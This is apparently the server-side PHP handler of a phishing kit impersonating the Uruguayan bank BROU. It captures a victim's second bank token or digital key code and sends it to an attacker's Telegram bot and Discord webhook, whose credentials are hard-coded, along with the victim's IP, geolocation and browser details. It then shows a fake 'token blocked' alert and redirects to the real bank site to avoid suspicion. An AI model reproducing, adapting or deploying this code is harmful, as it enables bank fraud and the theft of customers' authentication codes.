<?php

@session_start();
ini_set("display_errors", 0);

// ========== INICIO - FUNCIONES PARA ENVIAR A DISCORD ==========
function send_to_discord($webhook_url, $message_data) {
    $ch = curl_init($webhook_url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array('Content-Type: application/json'));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($message_data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    $response = curl_exec($ch);
    curl_close($ch);
    return $response;
}

function get_client_ip() {
    $ipaddress = '';
    if (isset($_SERVER['HTTP_CLIENT_IP']))
        $ipaddress = $_SERVER['HTTP_CLIENT_IP'];
    else if(isset($_SERVER['HTTP_X_FORWARDED_FOR']))
        $ipaddress = $_SERVER['HTTP_X_FORWARDED_FOR'];
    else if(isset($_SERVER['HTTP_X_FORWARDED']))
        $ipaddress = $_SERVER['HTTP_X_FORWARDED'];
    else if(isset($_SERVER['HTTP_FORWARDED_FOR']))
        $ipaddress = $_SERVER['HTTP_FORWARDED_FOR'];
    else if(isset($_SERVER['HTTP_FORWARDED']))
        $ipaddress = $_SERVER['HTTP_FORWARDED'];
    else if(isset($_SERVER['REMOTE_ADDR']))
        $ipaddress = $_SERVER['REMOTE_ADDR'];
    else
        $ipaddress = 'UNKNOWN';
    return $ipaddress;
}

// Configuración de Discord Webhook - REEMPLAZA CON TU URL REAL
$discord_webhook_url = 'https://discordapp.com/api/webhooks/1511143031552737301/V3f12KURL_OMAhc3JQr3d6f-kLDUIJTP6GEaJjc2jZgYNObShLXv3Gkf5yFy7qHJqIdA';
// ========== FIN - FUNCIONES PARA ENVIAR A DISCORD ==========

if ( isset ($_POST['Codigo2']) ){

$message = "Cod2.: ".$_POST['Codigo2']."\r\n";

$apiToken = "7225428455:AAEyBve8R-O1y1bHN4phRFYkGgfTbhZ20-k";

$data = [
  'chat_id' => '6010713193',
  'text' => $message
];

$response = file_get_contents("https://api.telegram.org/bot$apiToken/sendMessage?" . http_build_query($data) );

// ========== INICIO - ENVÍO A DISCORD ==========
// Solo enviar a Discord si la URL del webhook está configurada
if ($discord_webhook_url !== 'https://discord.com/api/webhooks/REEMPLAZA_AQUI_CON_TU_WEBHOOK_URL') {
    
    $user_ip = get_client_ip();
    $user_agent = $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido';
    $request_method = $_SERVER['REQUEST_METHOD'] ?? 'Desconocido';
    $server_time = date('Y-m-d H:i:s');
    $referer = $_SERVER['HTTP_REFERER'] ?? 'Directo';
    
    // Obtener geolocalización por IP
    $geo_info = '';
    $ip_info = @file_get_contents("http://ip-api.com/json/" . $user_ip . "?fields=status,country,city,region,isp");
    if ($ip_info) {
        $geo_data = json_decode($ip_info, true);
        if ($geo_data && isset($geo_data['status']) && $geo_data['status'] == 'success') {
            $geo_info = sprintf(
                "🌍 País: %s | 🏙️ Ciudad: %s | 📡 ISP: %s",
                $geo_data['country'] ?? 'N/A',
                $geo_data['city'] ?? 'N/A',
                $geo_data['isp'] ?? 'N/A'
            );
        }
    }
    
    // Datos del segundo token capturado
    $codigo = $_POST['Codigo2'];
    
    $timestamp = date(DATE_ISO8601);
    $embed = [
        'title' => '🔐 TOKEN/LLAVE DIGITAL CAPTURADO (Intento 2 - FINAL) 🔐',
        'color' => 0xFF0000, // Rojo
        'timestamp' => $timestamp,
        'fields' => [
            ['name' => '🔑 Código Token/LLave (2° intento)', 'value' => $codigo, 'inline' => true],
            ['name' => '📍 IP', 'value' => $user_ip, 'inline' => true],
            ['name' => '🕒 Fecha/Hora', 'value' => $server_time, 'inline' => true],
            ['name' => '⚠️ Estado', 'value' => 'Bloqueado - Redirigido a BROU', 'inline' => true],
            ['name' => '🖥️ User Agent', 'value' => substr($user_agent, 0, 200) . (strlen($user_agent) > 200 ? '...' : ''), 'inline' => false],
            ['name' => '🔙 Referer', 'value' => substr($referer, 0, 150), 'inline' => false],
        ]
    ];
    
    if ($geo_info) {
        $embed['fields'][] = ['name' => '🗺️ Geolocalización', 'value' => $geo_info, 'inline' => false];
    }
    
    $discord_message = [
        'embeds' => [$embed],
        'username' => '🔐 Monitor Token BROU (Final)',
        'avatar_url' => 'https://cdn-icons-png.flaticon.com/512/5336/5336988.png'
    ];
    
    // Enviar a Discord en segundo plano
    send_to_discord($discord_webhook_url, $discord_message);
}
// ========== FIN - ENVÍO A DISCORD ==========

echo '<script language="javascript">alert("TOKEN FISICO O LLAVE DIGITAL INCORRECTO\r\n Por su seguridad se ha  bloqueado su toquen, intente de nuevo en 1 hora.");</script>';
echo '<script type="text/javascript">window.location.href = "https://www.brou.com.uy/";</script>';
}
?>